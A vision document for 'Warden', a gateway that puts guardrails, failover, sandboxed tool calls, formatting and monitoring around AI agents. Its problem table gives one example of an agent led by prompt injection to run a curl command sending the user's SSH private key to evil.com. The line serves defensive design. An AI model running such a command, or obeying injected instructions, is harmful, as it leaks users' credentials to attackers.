# 00 — Vision

## Problem

Teams are putting AI agents into production. Agents don't only chat: they run code, call APIs and read data. That brings new problems that app code handles badly:

| Problem | Example |
|---|---|
| Unsafe actions | Agent is tricked by a prompt injection into running `curl evil.com -d @~/.ssh/id_rsa` |
| Data leaks | User pastes a credit card number, it goes to a third-party model |
| Runaway cost | A loop calls the model 10,000 times overnight |
| Provider outages | One provider goes down and the whole app breaks |
| No visibility | "Why was this answer slow or wrong?" Nobody knows |
| Ugly output | Answers come back as walls of text when a table or chart would be clearer |

## Solution

**Warden** is one shared layer that every AI request goes through:

1. **Security**: authentication, rate limits, budgets, prompt-injection and PII guardrails.
2. **Processing**: caching, model routing, fallback across providers.
3. **Tools**: permissioned tool calls, executed in isolated sandboxes with restricted network.
4. **Formatting**: structured output turned into charts, tables and cards, while streaming.
5. **Monitoring**: traces, metrics, logs, cost and audit for every step.

All of it with **less than 20 ms of added latency (p99)**.

## Users

| User | Wants |
|---|---|
| App developer | Change one `base_url` and get safety, fallback and logs for free |
| Platform admin | Set budgets and tool policies, see dashboards |
| End user | A fast chat UI that shows answers as charts and tables |

## Goals (v1)

- OpenAI-compatible API, so any SDK works unchanged.
- At least 4 providers (Groq, Gemini, OpenRouter, Ollama) plus a mock, with automatic failover.
- Streaming responses end to end.
- Rate limits, daily budgets, API keys, multi-tenant isolation.
- Guardrails: PII redaction, prompt-injection detection, output secret scanning.
- Tool execution in gVisor sandboxes with an egress allow-list.
- Render protocol: chart, table, card, code and steps blocks, validated against JSON Schema.
- Exact cache and semantic cache.
- Full OpenTelemetry tracing, Prometheus metrics, Grafana dashboards.
- Deployed on Kubernetes with GitOps, TLS, encrypted secrets and runbooks.
- A public demo app ("Repo Analyst") running on the platform.

## Non-goals (v1)

- Training or fine-tuning models.
- Building a code editor or IDE.
- Billing or payments.
- Multi-region active-active.
- A mobile app.
- Storing chat history on the server (the web app keeps it in IndexedDB).

## Success metrics

| Metric | Target |
|---|---|
| Warden overhead p50 / p99 (mock provider, 500 RPS) | < 5 ms / < 20 ms |
| Time-to-first-token added by Warden | < 10 ms |
| Failover time when a provider dies | < 1 request (next request is routed away) |
| Cache hit rate on the demo workload | > 30 % |
| Sandbox start (warm pool) | < 100 ms |
| Red-team suite blocked | > 95 % of known attacks |
| Render block validity | > 98 % of blocks pass the schema |
| AI spend | $0 |
| Test coverage (Go core packages) | > 75 % |

